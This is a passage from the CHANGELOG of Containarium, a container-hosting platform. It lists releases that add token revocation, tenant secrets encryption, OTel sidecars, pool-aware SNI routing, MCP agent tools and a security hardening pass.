- **Operational hardening pass** ([#239](https://github.com/FootprintAI/Containarium/pull/239), [#241](https://github.com/FootprintAI/Containarium/pull/241)). gosec inline directives, tightened file modes on operator-generated artifacts.

### Security — Process & tooling

- **`/swagger-ui/` gated behind admin role** ([#256](https://github.com/FootprintAI/Containarium/pull/256), audit A-LOW-1).
- **CI security scanners verified** ([#257](https://github.com/FootprintAI/Containarium/pull/257)). `gosec`, `govulncheck`, `trivy` all run on push, PR, and weekly; SARIF uploads to GitHub code scanning; `govulncheck` fails the build on known-fixed vulns.
- **`SECURITY.md` published** ([#257](https://github.com/FootprintAI/Containarium/pull/257)). Disclosure policy, SLAs, 90-day coordinated-disclosure window, scope.
- **Abuse-case regression suite** ([#259](https://github.com/FootprintAI/Containarium/pull/259), audit Phase 5.4). 12 scenarios in `internal/auth/abuse_test.go` — revoked-token replay, refresh-rotation replay, wrong-tenant access, scope confusion, tampered signature, `alg=none` confusion, etc. — that all MUST fail closed. CI tripwire for any future refactor that flips a deny to allow.

### Added — CLI / MCP surface

- **`containarium audit query` / `audit verify`** ([#280](https://github.com/FootprintAI/Containarium/pull/280)).
- **`containarium token revoke` / `list-revoked` / `inspect`** ([#249](https://github.com/FootprintAI/Containarium/pull/249), [#278](https://github.com/FootprintAI/Containarium/pull/278), [#279](https://github.com/FootprintAI/Containarium/pull/279)).
- **`containarium secrets migrate-to-envelope` / `envelope-coverage`** ([#270](https://github.com/FootprintAI/Containarium/pull/270)).
- **`containarium secrets set --delivery=env|file`** ([#274](https://github.com/FootprintAI/Containarium/pull/274)).
- **`RefreshToken` REST / gRPC endpoint** at `POST /v1/tokens/refresh` ([#255](https://github.com/FootprintAI/Containarium/pull/255)).
- **`RevokeToken` / `ListRevokedTokens` REST / gRPC endpoints** at `POST /v1/tokens/revoke` and `GET /v1/tokens/revoked` ([#249](https://github.com/FootprintAI/Containarium/pull/249), [#278](https://github.com/FootprintAI/Containarium/pull/278)).
- **MCP `revoke_token`** tool ([#252](https://github.com/FootprintAI/Containarium/pull/252)).

### Documentation

- **Zero-trust audit and remediation TODO** at [`docs/security/ZERO-TRUST-AUDIT.md`](docs/security/ZERO-TRUST-AUDIT.md) and [`docs/security/ZERO-TRUST-TODO.md`](docs/security/ZERO-TRUST-TODO.md) — full audit, all 41 numbered items now `[x]`.
- **Operator security runbook** at [`docs/security/OPERATOR-SECURITY-RUNBOOK.md`](docs/security/OPERATOR-SECURITY-RUNBOOK.md) ([#262](https://github.com/FootprintAI/Containarium/pull/262), expanded across the session). Covers token lifecycle, leak response, agent-token least-privilege, JWT/Postgres credential rotation, KMS envelope rollout for both Vault and GCP, image digest pinning + verification, auditing administrative actions, `/wake/` lockdown.
- **Design notes** at [`docs/security/KMS-ENVELOPE-DESIGN.md`](docs/security/KMS-ENVELOPE-DESIGN.md), [`docs/security/IMAGE-DIGEST-VERIFY-DESIGN.md`](docs/security/IMAGE-DIGEST-VERIFY-DESIGN.md), [`docs/security/SECRETS-ENV-VAR-RISK.md`](docs/security/SECRETS-ENV-VAR-RISK.md) ([#258](https://github.com/FootprintAI/Containarium/pull/258), [#267](https://github.com/FootprintAI/Containarium/pull/267)) — threat model + multi-phase rollout for each major remediation.
- **Phase-0 operator runbook** at [`docs/security/PHASE-0-OPERATOR-RUNBOOK.md`](docs/security/PHASE-0-OPERATOR-RUNBOOK.md) ([#232](https://github.com/FootprintAI/Containarium/pull/232)).
- **README architecture and security sections** updated to reflect the new gates and env-var surface.

### Breaking

- **JWT validation now requires `iss` and `aud`**. Tokens minted by older `containarium token generate` (pre-#231) won't validate. Operators must re-mint any long-lived tokens — `containarium token inspect <token>` shows whether the claims are present.
- **`/swagger-ui/` requires admin auth** ([#256](https://github.com/FootprintAI/Containarium/pull/256)). Unauthenticated callers get 401; non-admin callers get 403.
- **WebSocket auth via `?token=` is removed** ([#245](https://github.com/FootprintAI/Containarium/pull/245)). Clients must use the `Sec-WebSocket-Protocol` subprotocol form. The CLI was updated in the same PR; out-of-tree integrations need to follow.
- **Terraform sentinel SSH default narrowed** ([#237](https://github.com/FootprintAI/Containarium/pull/237)). New deployments require an explicit `allowed_ssh_sources` rather than getting `0.0.0.0/0`. Existing deployments are not auto-tightened — operators flip the var to opt in.

## [0.17.0] - 2026-05-18

Ships **pool-aware container placement and per-pool base-domain SNI routing** end-to-end. A single sentinel can now front multiple parent domains, and a single backend can host workloads under several of them — enabling consolidation across previously-separate clusters without merging their app domains.

### Added

- **Pool selector for container placement** ([#204](https://github.com/FootprintAI/Containarium/pull/204)) — `--pool` flag on `containarium create` (and matching `pool` arg on the MCP `create_container` tool) routes a new container to any healthy backend tagged with that pool. Validates consistency when both `--pool` and `--backend-id` are set; errors on no-matching-backend rather than silently falling back. The `Container` message now round-trips the `pool` field on Create / List / Get responses so callers can see where their container actually landed. Foundation for sharing one control plane across physically-separated workloads.
- **Per-pool base-domain SNI routing** ([#205](https://github.com/FootprintAI/Containarium/pull/205)) — primaries advertise one or more `--public-base-domain` values; the sentinel's SNI router suffix-matches inbound TLS against them after exact-`Hostname`/`Alias` matching and before the legacy fallback. Removes the requirement to register every container hostname as an explicit `--public-aliases` entry. Longest-suffix-wins for nested base domains; ties across primaries fail closed rather than picking arbitrarily.
- **Multi-domain primaries** ([#207](https://github.com/FootprintAI/Containarium/pull/207)) — `--public-base-domain` is now repeatable on both `containarium daemon` and `containarium tunnel`, so one backend can host workloads under several parent domains simultaneously. Enables a single peer to serve, for example, both its own pool's subdomain space and migrated workloads published under a different parent.
- **`MonitoringEnabled` column in `containarium list`** ([#202](https://github.com/FootprintAI/Containarium/pull/202)) — the new `MON` column makes it visible at a glance which containers have application-emitted OTel turned on.

### Fixed

- **Per-container disk usage on the `dir` storage backend** ([#203](https://github.com/FootprintAI/Containarium/pull/203)) — `containarium list`, MCP `get_metrics`, and the OTel collector all reported 0 B for disk usage on hosts that init Incus with the `dir` driver (e.g. lab boxes without a zpool). Incus only fills `state.Disk["root"].Usage` when the backend has filesystem-level quota accounting (zfs / btrfs); on dir backends the field stays empty and there was no fallback. `GetContainerMetrics` now walks the container's rootfs (`/var/lib/incus/storage-pools/<pool>/containers/<name>/rootfs`, same path `du -bs` would) and reports the sum. The walk runs only when Incus's native value is zero, so zfs / btrfs hosts pay nothing.

### Documentation

- **Per-pool base-domain design** ([#205](https://github.com/FootprintAI/Containarium/pull/205), [#207](https://github.com/FootprintAI/Containarium/pull/207)) — `docs/PER-POOL-BASE-DOMAIN.md` covers the SNI router precedence, longest-wins / fail-closed semantics, and the lab-hosts-multiple-domains worked example.
- **Secrets master-keyfile operator runbook** ([#201](https://github.com/FootprintAI/Containarium/pull/201)) — `docs/SECRETS-OPERATIONS.md` documents `/etc/containarium/secrets.key` lifecycle: backup, restore, rotation. Companion to the v0.16.13 secrets management release.
- **Cluster-cutover runbook** ([#206](https://github.com/FootprintAI/Containarium/pull/206)) — `docs/CUTOVER-DEMO-INTO-PROD-SENTINEL.md` walks through migrating a standalone cluster into an existing sentinel as a `pool=demo` peer, with pre-flight, the `curl --resolve` keystone-verification before DNS changes, and a non-destructive rollback path within the DNS-TTL window.

### Breaking

- **`/sentinel/primaries` registration body**: the `base_domain` field (introduced in unreleased Phase 3) was renamed `base_domains` (string → array) as part of #207 to support multi-domain primaries. Any out-of-tree integration that POSTed JSON with the singular form needs to update. The CLI flags (`--public-base-domain` on `containarium daemon` and `containarium tunnel`) are backward-compatible: a single value still works; the change is that the flag is now repeatable. No live deployments shipped the singular wire format, so this is a clean cutover.

## [0.16.13] - 2026-05-16

Ships the **tenant secrets management API** end-to-end (CLI + MCP + REST + gRPC), plus the documentation Approvals that landed alongside it.

### Added

- **Tenant secrets management** ([#194](https://github.com/FootprintAI/Containarium/pull/194), [#195](https://github.com/FootprintAI/Containarium/pull/195), [#196](https://github.com/FootprintAI/Containarium/pull/196), [#197](https://github.com/FootprintAI/Containarium/pull/197), [#198](https://github.com/FootprintAI/Containarium/pull/198), [#199](https://github.com/FootprintAI/Containarium/pull/199)) — daemon-managed `set / get / list / delete / refresh` of tenant secrets (API keys, DB passwords, OAuth tokens). AES-256-GCM with `(username, name)` as AAD, master key auto-generated at `/etc/containarium/secrets.key` on first daemon start (mode 0400; back this up off-host). Stored as ciphertext in `containarium-core-postgres`; the daemon stamps decrypted values as `environment.<NAME>=<value>` on the LXC at every `CreateContainer` / `StartContainer`, so apps inside docker read them via compose `${VAR}` interpolation — same pattern as `--monitoring`. CLI: `containarium secrets {set,get,list,delete,refresh} <user> ...`. MCP: 5 new tools (count: 22 → 27). The 6-phase implementation from `docs/SECRETS-MANAGEMENT-DESIGN.md` (Approved) shipped in order: proto + crypto helper → Postgres store → server impl → env-var stamping → CLI → MCP.
- **Sidecar image is public on GHCR** ([#193](https://github.com/FootprintAI/Containarium/pull/193)) — `ghcr.io/footprintai/containarium-otel-sidecar:vX.Y.Z` is anonymously pullable now (org admin enabled public packages). The compose snippet from `containarium sidecar otel compose <user>` references GHCR directly; `make sidecar-build-otel` stays for dev iteration.

### Documentation

- **Platform sidecar pattern** ([#185](https://github.com/FootprintAI/Containarium/pull/185), [#186](https://github.com/FootprintAI/Containarium/pull/186)) — `docs/PLATFORM-SIDECAR-DESIGN.md` (Approved). Generic primitive for cross-cutting concerns (telemetry, log shipping, file scanning, audit). Each sidecar is a small Docker image on GHCR, identity flows in via LXC-env compose interpolation, image versions track the Containarium project version.
- **OTel sidecar design** ([#184](https://github.com/FootprintAI/Containarium/pull/184), [#186](https://github.com/FootprintAI/Containarium/pull/186)) — `docs/OTEL-AGENT-RELAY-DESIGN.md` (Approved). Pivoted from "Containarium installs systemd unit inside each LXC" to docker-compose-sidecar form. Closes the docker-in-LXC env-passthrough gap discovered while rolling `--monitoring` to prod ([#183](https://github.com/FootprintAI/Containarium/pull/183)).
- **Secrets management design** ([#194](https://github.com/FootprintAI/Containarium/pull/194), [#195](https://github.com/FootprintAI/Containarium/pull/195)) — `docs/SECRETS-MANAGEMENT-DESIGN.md` (Approved). Full design doc that drove the v0.16.13 implementation above.
- **Per-container ZFS encryption design** ([#178](https://github.com/FootprintAI/Containarium/pull/178), [#179](https://github.com/FootprintAI/Containarium/pull/179)) — `docs/ZFS-PER-CONTAINER-ENCRYPTION-DESIGN.md` (Approved). Per-tenant `encryptionroot` model with pluggable `KeyProvider`; five lifecycle hooks. Blocked on the cloud-side multi-tenancy work.

### Operator notes

- **Prod rollout of `--monitoring`** on `api`, `facelabor`, `pes`, `voicegpt`, `wordpress` (2026-05-16). All five are docker-in-LXC, so the LXC env is stamped but per-service docker passthrough is still up to each app team — see the new sidecar pattern for the zero-compose-change alternative.

## [0.16.12] - 2026-05-16

Two unrelated fills:

- **Sidecar image local-build stopgap** while GHCR is org-private — `make sidecar-build-otel` plus an updated compose-snippet preamble so operators aren't blocked on the registry-visibility change.
- **`ResizeContainer` end-to-end** — server has had it since v0.16.4; this release wires the client wrappers, replaces the remote-CLI stub with a real call, and adds the `resize_container` MCP tool. Tenants can now hot-resize CPU / memory / disk on a running container via CLI or MCP without an SSH-to-the-backend ritual.

### Added

- **`make sidecar-build-otel`** ([#190](https://github.com/FootprintAI/Containarium/pull/190)) — builds the otel-sidecar Docker image locally from `sidecars/otel-sidecar/`, tag matching `pkg/version`. The compose snippet `containarium sidecar otel compose <user>` now references the local tag (`containarium-otel-sidecar:vX.Y.Z`) and reminds the operator to run the make target. GHCR pipeline keeps running for authenticated org users + a future public flip.
- **`resize_container` MCP tool** + remote-CLI implementation + gRPC/HTTP client wrappers ([#191](https://github.com/FootprintAI/Containarium/pull/191)) — `containarium resize alice --memory 8GB --server …` (or the equivalent MCP call) now actually hot-resizes the container instead of returning "not yet implemented" with an SSH suggestion. At least one of `--cpu` / `--memory` / `--disk` is required; disk can only grow (server rejects shrinks). MCP tool count bumped 21 → 22.

## [0.16.11] - 2026-05-16

Lands the **platform sidecar pattern** as designed in [#185](https://github.com/FootprintAI/Containarium/pull/185) / [#186](https://github.com/FootprintAI/Containarium/pull/186): a small set of platform-published Docker images tenants compose into their LXC's stack to layer cross-cutting concerns (telemetry today; logs / scanning / audit next). The OTel sidecar is the first instance — tenants who'd had to plumb `OTEL_*` env passthrough across every compose service can now drop in a sidecar reference and let it stamp identity automatically.

This release also tags the first sidecar image release: `ghcr.io/footprintai/containarium-otel-sidecar:v0.16.11`. Image versions track the Containarium project version — daemon and sidecars move together.

### Added

- **`containarium-otel-sidecar` Docker image + GH Actions build pipeline** ([#187](https://github.com/FootprintAI/Containarium/pull/187)) — `sidecars/otel-sidecar/` directory ships a Debian-slim Dockerfile that wraps `otelcol-contrib v0.110.0` (matches the central collector). Entrypoint validates the four required identity env vars (`CONTAINARIUM_CONTAINER_ID`, `CONTAINARIUM_BACKEND_ID`, `CONTAINARIUM_TENANT_ID`, `OTEL_EXPORTER_OTLP_ENDPOINT`) and fail-closes with a docs-link message if any are missing. Baked-in config uses the `resource` processor to `upsert` platform-controlled `container.id`/`backend.id` (overrides app-claimed values for anti-spoofing) and `insert` tenant-overridable `service.namespace`/`service.version`. `.github/workflows/sidecars.yml` triggers on every `v*` tag and publishes three tags per release: `:v0.16.11` (immutable), `:v0.16` (minor moving), `:latest-stable`.

- **Daemon stamps split `CONTAINARIUM_*` env vars alongside `OTEL_RESOURCE_ATTRIBUTES`** ([#187](https://github.com/FootprintAI/Containarium/pull/187)) — `pkg/core/container/otel.go` now writes three additional env keys (`CONTAINARIUM_CONTAINER_ID`, `CONTAINARIUM_BACKEND_ID`, `CONTAINARIUM_TENANT_ID`) on `--monitoring=true` LXCs. The split form feeds the sidecar's compose `${VAR}` interpolation; the legacy comma form keeps non-sidecar apps (native LXC processes, agent-box, etc.) working unchanged. `ToggleMonitoring disable` cleans both forms.

- **`containarium sidecar otel compose <username>` CLI** ([#188](https://github.com/FootprintAI/Containarium/pull/188)) — prints a ready-to-paste docker-compose snippet that adds the OTel sidecar to the named LXC's stack. Output uses `${VAR}` interpolation against the LXC's env (not hardcoded values) so it stays in sync as Containarium re-stamps via ToggleMonitoring / MoveContainer; current literal values appear as inline comments for verification. Read-only — never writes to tenant files (decision P2 of the platform-sidecar design). Image tag in the output tracks the project version.

### Documentation

- **Platform sidecar pattern** ([#185](https://github.com/FootprintAI/Containarium/pull/185), [#186](https://github.com/FootprintAI/Containarium/pull/186)) — `docs/PLATFORM-SIDECAR-DESIGN.md` (Approved) establishes the generic primitive: image contract (read identity from env, share netns/filesystem with target, fail-closed on missing identity), naming convention, GHCR registry, version-tracking-project policy, CVE response calendar. `log-sidecar` / `scanner-sidecar` / `audit-sidecar` follow this contract when shipped.
- **OTel sidecar image** ([#186](https://github.com/FootprintAI/Containarium/pull/186)) — `docs/OTEL-AGENT-RELAY-DESIGN.md` (Approved). Rewritten from the rejected "Containarium installs systemd unit inside each LXC" v0 draft to the docker-compose-sidecar form. Documents the baked-in config, override semantics, and lifecycle.

## [0.16.10] - 2026-05-15

Small follow-on to v0.16.9. Closes the `ToggleMonitoring` v2 TODO from the approved OTel design so operators can retrofit OTel onto containers that were created before `--monitoring` existed.

### Added

- **`ToggleMonitoring` RPC for live OTel enable/disable** ([#181](https://github.com/FootprintAI/Containarium/pull/181)) — `containarium monitoring enable|disable <username>` (CLI) / `toggle_monitoring` (MCP) / `POST /v1/containers/{username}/monitoring` (REST). Stamps the four `OTEL_*` env vars onto the LXC's Incus config and restarts the container so the new env reaches the app process. Disable path uses a new `incus.Client.UnsetEnv` that deletes the keys rather than setting empty strings (some OTel SDKs flag empty `OTEL_EXPORTER_OTLP_ENDPOINT` as misconfig). Refuses core containers. Use this to retrofit monitoring onto exposed-port containers created before v0.16.9.

## [0.16.9] - 2026-05-15

This release lands **application-emitted OpenTelemetry** (per-container opt-in, metrics-only v1) and **pool-level ZFS native encryption** for self-hosters. Together they close two long-standing observability + at-rest-encryption gaps; both are off-by-default so existing deployments inherit current behavior.

### Added

- **Per-container `--monitoring` flag for OTel app telemetry** ([#175](https://github.com/FootprintAI/Containarium/pull/175)) — `containarium create alice --monitoring` (or `monitoring: true` over MCP/proto) stamps `OTEL_EXPORTER_OTLP_ENDPOINT`, `OTEL_SERVICE_NAME`, `OTEL_EXPORTER_OTLP_PROTOCOL`, and `OTEL_RESOURCE_ATTRIBUTES` (container.id, backend.id) into the new LXC's environment via Incus `environment.*` config keys. Apps that pull in any OTel SDK auto-discover the endpoint and start emitting; apps without an SDK ignore the vars. Default off — opt-in per container. `AdoptMigratedContainer` re-stamps env vars after `MoveContainer` so migrated containers point at the destination VM's collector.

- **Core OTel collector LXC + cardinality guard + IP map** ([#176](https://github.com/FootprintAI/Containarium/pull/176)) — new `containarium-core-otelcollector` LXC running `otelcol-contrib v0.110.0` is provisioned alongside VictoriaMetrics on daemon startup. Boot priority 75, 1GB ZFS reservation, OTLP/HTTP :4318 + gRPC :4317 receivers, `otlphttp` exporter to local VM at `:8428/opentelemetry`. Anti-spoofing via `attributes/identity` processor stamping `source.ip` from `client.address`. Cardinality guard drops a default PII list (`request_id`, `trace_id`, `user_email`, `session_id`, `correlation_id`); operators extend via new `--otel-drop-labels=a,b,c` daemon flag. Daemon pushes `/var/lib/containarium/container_ips.json` to the collector on every container create/delete/adopt (v1 maintains the JSON; v2 will materialize `container.id` once a custom processor or auto-regenerated OTTL lands). Full design at `docs/OTEL-COLLECTOR-DESIGN.md`.

- **Pool-level ZFS native encryption (opt-in)** ([#177](https://github.com/FootprintAI/Containarium/pull/177)) — both install paths accept an optional keyfile flag that creates the data ZFS pool with `encryption=on`, `keyformat=raw`, `keylocation=file://<path>`. Every container dataset inherits encryption from the parent pool; the daemon needs no code change. GCE: new `zfs_encryption_keyfile` terraform module variable. Bare-metal: new `--zfs-encryption-keyfile PATH` flag on `setup-gpu-host.sh`. The keyfile auto-generates on first run (32 random bytes, `chmod 0400`), with a loud "back it up off-host" warning. Combine with GCP CMEK on the boot disk for defense in depth. Per-container/per-tenant encryption stays deferred to cloud multi-tenancy work; `docs/ZFS-PER-CONTAINER-ENCRYPTION-DESIGN.md` ([#178](https://github.com/FootprintAI/Containarium/pull/178), [#179](https://github.com/FootprintAI/Containarium/pull/179)) is Approved and waiting for that to land.

### Documentation

- **OTel collector design** ([#173](https://github.com/FootprintAI/Containarium/pull/173), [#174](https://github.com/FootprintAI/Containarium/pull/174)) — `docs/OTEL-COLLECTOR-DESIGN.md` documents the metrics-only v1 (per-container `--monitoring`, anti-spoofing via `attributes/identity`, cardinality guard, source-IP attribution v1/v2 split). Status: Approved with all 5 open questions resolved.
- **Per-container ZFS encryption design** ([#178](https://github.com/FootprintAI/Containarium/pull/178), [#179](https://github.com/FootprintAI/Containarium/pull/179)) — `docs/ZFS-PER-CONTAINER-ENCRYPTION-DESIGN.md` captures the deferred multi-tenancy path: `KeyProvider` interface, per-tenant `encryptionroot` model, five daemon lifecycle hooks, `MoveContainer` integration with `KeyRef` migration metadata. Status: Approved, blocked on cloud multi-tenancy.

## [0.16.8] - 2026-05-14

This release is a punch-list of robustness fixes — six bug fixes / small features that collectively close several silent-failure modes in the container lifecycle, MCP surface, and telemetry path. Everything in here came out of yesterday's demo-recording session and the cleanup that followed; each item was reproduced live before being fixed.

### Fixed

- **`--network=host` for rootless podman in `app deploy`** ([#166](https://github.com/FootprintAI/Containarium/pull/166)) — `runContainer` switched from `-p <port>:<port>` to `--network=host`. Rootless podman publishes `-p` ports only in the user's slirp4netns namespace, invisible to the LXC's main netns where Caddy lives, producing 502s on the public hostname. `--network=host` makes the bound port reachable on the LXC's eth0 directly. Trade-off: one-app-per-LXC port isolation, which matches Containarium's actual deployment model.

- **`DeleteContainer` cascade cleanup** ([#167](https://github.com/FootprintAI/Containarium/pull/167)) — deleting a container used to remove the LXC and leave six other resources orphaned: route store row, Caddy srv0 route (resurrected by `RouteSyncJob`'s 5s tick), Caddy TLS automation subject, host-side Linux user account, `/home/<user>` dir, and the sshpiper entry (auto-reaped). The cascade now runs inside `DeleteContainer`: route store first (so the sync job doesn't fight it), then TLS subject, then `userdel --remove`. sshpiper config reaps on the next keysync (2 min). Closes the "public hostname still 502s after delete" bug.

- **`AddSSHKey` / `RemoveSSHKey` RPCs no longer return "not implemented yet"** ([#168](https://github.com/FootprintAI/Containarium/pull/168)) — the proto declared `POST /v1/containers/{username}/ssh-keys` and `DELETE /v1/containers/{username}/ssh-keys/{ssh_public_key}` and both returned 500. The intended recovery path when an ephemeral key was lost (generate new key, POST the public half, ssh in) was unreachable. New helpers in `pkg/core/container` write the host-side `/home/<user>/.ssh/authorized_keys` atomically (temp + rename, 0600 mode, idempotent). Sentinel keysync propagates the new key within ~2 minutes.

- **MCP tool error surfacing** ([#157, prior release](https://github.com/FootprintAI/Containarium/pull/157)) — task #62 was already shipped; bookkeeping closed it this release. Tool execution errors now appear in both `message` and `data` fields of the JSON-RPC error response so clients that render only the top-level `message` field (Claude Code) see the actual diagnostic instead of a generic "Tool execution failed."

- **Conntrack event channel no longer saturates** ([#170](https://github.com/FootprintAI/Containarium/pull/170)) — the Linux conntrack monitor was subscribing to NEW + UPDATE + DESTROY groups. The kernel emits UPDATE events ~1Hz per active connection plus on every TCP state transition, so even tens of connections produce thousands of events per second, filling the 8192-buffered channel within seconds. Now subscribes only to NEW + DESTROY — interim byte counts come from `Snapshot()` on demand, final byte counts arrive with DESTROY. ~100x reduction in event volume.

### Added

- **`CONTAINARIUM_JWT_TOKEN_FILE` for restart-free token rotation** ([#169](https://github.com/FootprintAI/Containarium/pull/169)) — alternative to `CONTAINARIUM_JWT_TOKEN`. When set, the MCP server's Client re-reads the file on every API request, so rotating the token is `mv newtoken oldpath` — no MCP process restart required. Empty/missing file surfaces a pre-flight error rather than sending an empty Bearer to the server. Long-running MCP clients (Claude Code, Cursor, etc.) now survive operator-side token rotation without manual intervention.

## [0.16.7] - 2026-05-14

### Fixed

- **Sentinel simple-proxy mode: real client IP via userspace PROXY v2 forwarder** ([#161](https://github.com/FootprintAI/Containarium/pull/161)) — `--proxy-protocol` was a no-op in simple-proxy deployments (single GCP spot VM behind the sentinel, e.g. the demo cluster). Those deployments use kernel iptables DNAT, which can't inject a PROXY v2 frame, so the downstream Caddy saw the post-MASQUERADE bridge gateway IP (`10.0.3.1`) instead of the real client IP. Now when `--proxy-protocol` is set on the sentinel and ConnMux isn't owning `:443` (i.e. tunnel/multi-pool modes that already had PROXY v2 via the SNI router), the sentinel spins up a userspace TCP forwarder on `:80`/`:443` that dials the backend and prepends a PROXY v2 header. Lab/prod (ConnMux path) behavior is unchanged.
- **MCP `create_container`: auto-save ephemeral private key** ([#160](https://github.com/FootprintAI/Containarium/pull/160)) — when the agent omits `ssh_keys`, the MCP server generates an ed25519 keypair locally, installs the public half on the container, and returns the private half in the response. It now also writes the key to `$CONTAINARIUM_KEYS_DIR` (default `$HOME/.containarium/keys/<username>`) with mode 0600 itself, so the agent no longer has to remember the save step — losing it between the create call and the next ssh/push/sync call was a real failure mode (the daemon doesn't keep a copy server-side).

## [0.16.6] - 2026-05-13

### Fixed

- **`ensureHTTPApp` no longer 409s on every daemon startup** ([#157](https://github.com/FootprintAI/Containarium/pull/157)) — `ensureHTTPApp` strict-decoded the Caddy `/config/apps/http` response into the typed `CaddyHTTPApp`, whose `Handle []CaddyHandler` is an interface slice that `encoding/json` cannot unmarshal into. On every daemon startup where Caddy already had a non-empty http app the decode failed, the code fell through to a PUT that returned `409 key already exists: http`, and the daemon silently lost every Caddy update that depended on `EnsureServerConfig` having succeeded — notably the TLS subject + `srv0` route for a newly-connected tunnel-promoted pool primary. Probe with `map[string]json.RawMessage` instead.

## [0.16.5] - 2026-05-12

This release lands the **MCP-first agent dev loop**: an agent (Claude Code, Cursor, Cline, …) can now create a container, ship code into it via real `git push`, expose it on a public hostname, run security scans, and diagnose failures — all through tools that share Go entry points with their CLI counterparts. Plus the `pkg/core` extraction that makes the cloud-daemon (separate repo) possible.

(v0.16.4 was tagged but its CHANGELOG entry was skipped; this release covers all changes since v0.16.3.)

### Added

#### MCP tool surface (the headline)

- **`debug_container`** ([#139](https://github.com/FootprintAI/Containarium/pull/139)) — one-call diagnostic for SSH failures. Inspects host-side state the agent can't see (Linux user account presence, shell wrapper existence, recent sshd journal lines matching the user), returns a structured `{containerState, hostUserExists, hostUserShell, hostUserShellExists, recentSshdRejections, likelyCause, nextActions, sourceRepo, daemonVersion}`. The pre-PR session's SSH spiral was the motivating case: every "Connection closed" had a real explanation in the daemon, just nowhere visible to the caller.
- **`push` + `sync`** ([#150](https://github.com/FootprintAI/Containarium/pull/150), [#152](https://github.com/FootprintAI/Containarium/pull/152)) — two ways to ship code into a container.
  - `push`: real `git push` over SSH against a container-hosted bare repo at `~/work.git`, with a post-receive hook that checks out the working tree and runs an optional `deploy_cmd` (Heroku-style release flow). First call auto-bootstraps the bare repo + hook + local git remote `containarium-<user>`; subsequent calls just `git push`. Vanilla `git push containarium-<user> main` from any local clone works too.
  - `sync`: rsync-style mirror — ships content-hash delta of the working dir, including `.git/` so committed history + uncommitted modifications + untracked files + stash refs all carry over. `--delete` opt-in, sensible exclude defaults (`node_modules/`, `.terraform/`, `__pycache__`, `.env*`, ...).
- **`security_scan` + `security_findings` + `security_remediate`** ([#151](https://github.com/FootprintAI/Containarium/pull/151)) — agent-driven security workflow over the daemon's existing ClamAV / pentest / ZAP subsystems. Normalized cross-scanner finding shape with `kind`, `severity`, `title`, `target`, `fixAvailable`. `security_remediate` calls the daemon's existing `RemediatePentestFinding` (one-shot package upgrade); ClamAV/ZAP findings surface as `fixAvailable: false` until quarantine/sanitizer flows ship. Tool descriptions emphasize **operator-invoked one-shot use** — the hosted continuous variant is a cloud-only feature ([cloud PRD](https://github.com/FootprintAI/Containarium-cloud), `prd/cloud/security-patch-agent.md`).
- **`sync_ssh_config`** ([#130](https://github.com/FootprintAI/Containarium/pull/130)) — generate a self-contained `~/.containarium/ssh_config` for every reachable container; one-time `Include ~/.containarium/ssh_config` line in `~/.ssh/config` and then `ssh <name>` works directly.
- **`list_routes`** ([#156](https://github.com/FootprintAI/Containarium/pull/156)) — read-side counterpart to `expose_port`. Lists the proxy routes currently registered on the sentinel with their target container IP+port, active state, and app metadata. Optional `username` + `active_only` filters. Closes the audit gap so agents can answer "is this hostname already taken?" without ssh-ing in.
- **`get_backend`** ([#124](https://github.com/FootprintAI/Containarium/pull/124)) — fetch a single backend by ID with the same fields as `list_backends`.
- **`create_container` ephemeral keypair generation** ([#130](https://github.com/FootprintAI/Containarium/pull/130)) — when `ssh_keys` is omitted, generate an ed25519 keypair client-side, install the public half, return the private half in the response with a ready-to-paste `ssh -i …` command using `$CONTAINARIUM_SENTINEL_HOST`.
- **MCP tool descriptions are now agent-discovery affordances** ([#130](https://github.com/FootprintAI/Containarium/pull/130), [#147 conventions](https://github.com/FootprintAI/Containarium/pull/147)) — `create_container`'s description points at `push` / `sync` / `debug_container` / `expose_port` / `sync_ssh_config` so agents discover the full workflow from a single tool listing.

#### agent-box (in-the-box MCP)

- **`process_start` / `process_list` / `process_kill`** ([#126](https://github.com/FootprintAI/Containarium/pull/126)) — Manage background processes inside a Containarium box (dev servers, long-running tests, etc.) without spawning shells.
- **`tail_log`** ([#123](https://github.com/FootprintAI/Containarium/pull/123)) — Watch a log file as it grows; tool emits new content with metadata so the agent can decide when to stop.
- **MCP Roots support** — agent-box's filesystem operations align with the MCP client's workspace roots, matching the upstream `modelcontextprotocol/servers` reference behavior.

#### Demo cluster as a shipped artifact

- **`terraform/gce-demo/`** ([#127](https://github.com/FootprintAI/Containarium/pull/127)) — reproducible demo cluster (sentinel + spot backend) any operator can stand up in ~7 minutes. Consumes the shared `terraform/modules/containarium/` module; defaults are sized for the recorded-demo flow.

#### Cloud encryption posture

- **CMEK opt-in in the terraform module** ([#142](https://github.com/FootprintAI/Containarium/pull/142)) — new `kms_key_self_link` variable wires customer-managed encryption keys to backend boot disk, persistent data PD, and sentinel boot disk. Empty (default) = Google-managed-keys, no behavior change.
- **At-rest encryption posture doc** ([#143](https://github.com/FootprintAI/Containarium/pull/143)) — `docs/SECURITY-ENCRYPTION-AT-REST.md` documents what we encrypt today, what we don't, who holds the keys, and a vendor-questionnaire cheatsheet. Pairs with the cloud-side per-tenant encryption PRD (drafted in the Containarium-cloud repo).

#### Architecture / refactor

- **`pkg/core/` extraction** ([#138](https://github.com/FootprintAI/Containarium/pull/138) consolidating #133–#137) — `internal/container`, `internal/incus`, `internal/network`, `internal/ostype`, `internal/stacks`, `internal/coresys`, `internal/expose`, `internal/ospkg` all moved to `pkg/core/`, with `Backend` / `Store` interfaces extracted so the cloud-daemon (separate repo) can consume the same core via Go module import. ~9,350 LOC moved; no behavior change. Backend interface extends to 21+ methods covering lifecycle, exec, files, config, devices, labels, server info, metrics; consumers depend on the interface (or narrower subsets declared at the call site) for mockability. Package-level `doc.go` files added per `pkg/core` package ([#148](https://github.com/FootprintAI/Containarium/pull/148)).

#### Conventions

- **CLAUDE.md: proto-first + strong-typing** ([#147](https://github.com/FootprintAI/Containarium/pull/147)) — codifies the contract-first convention (`.proto` → buf generate → gRPC stubs + grpc-gateway REST shim + OpenAPI doc + typed client) and bans hand-rolled `net/http` handlers for customer-facing endpoints. Companion strong-typing rule rejects bare strings where proto enums fit and `map[string]interface{}` where structs do.

### Fixed

- **MCP error messages now reach the operator** ([#153](https://github.com/FootprintAI/Containarium/pull/153)) — `handleToolsCall` previously returned a constant `"Tool execution failed"` in JSON-RPC's `message` field and the actual `err.Error()` in `data`. Most MCP clients (including Claude Code) only render `message`, so every tool failure looked identical. Now the err string lands in both.
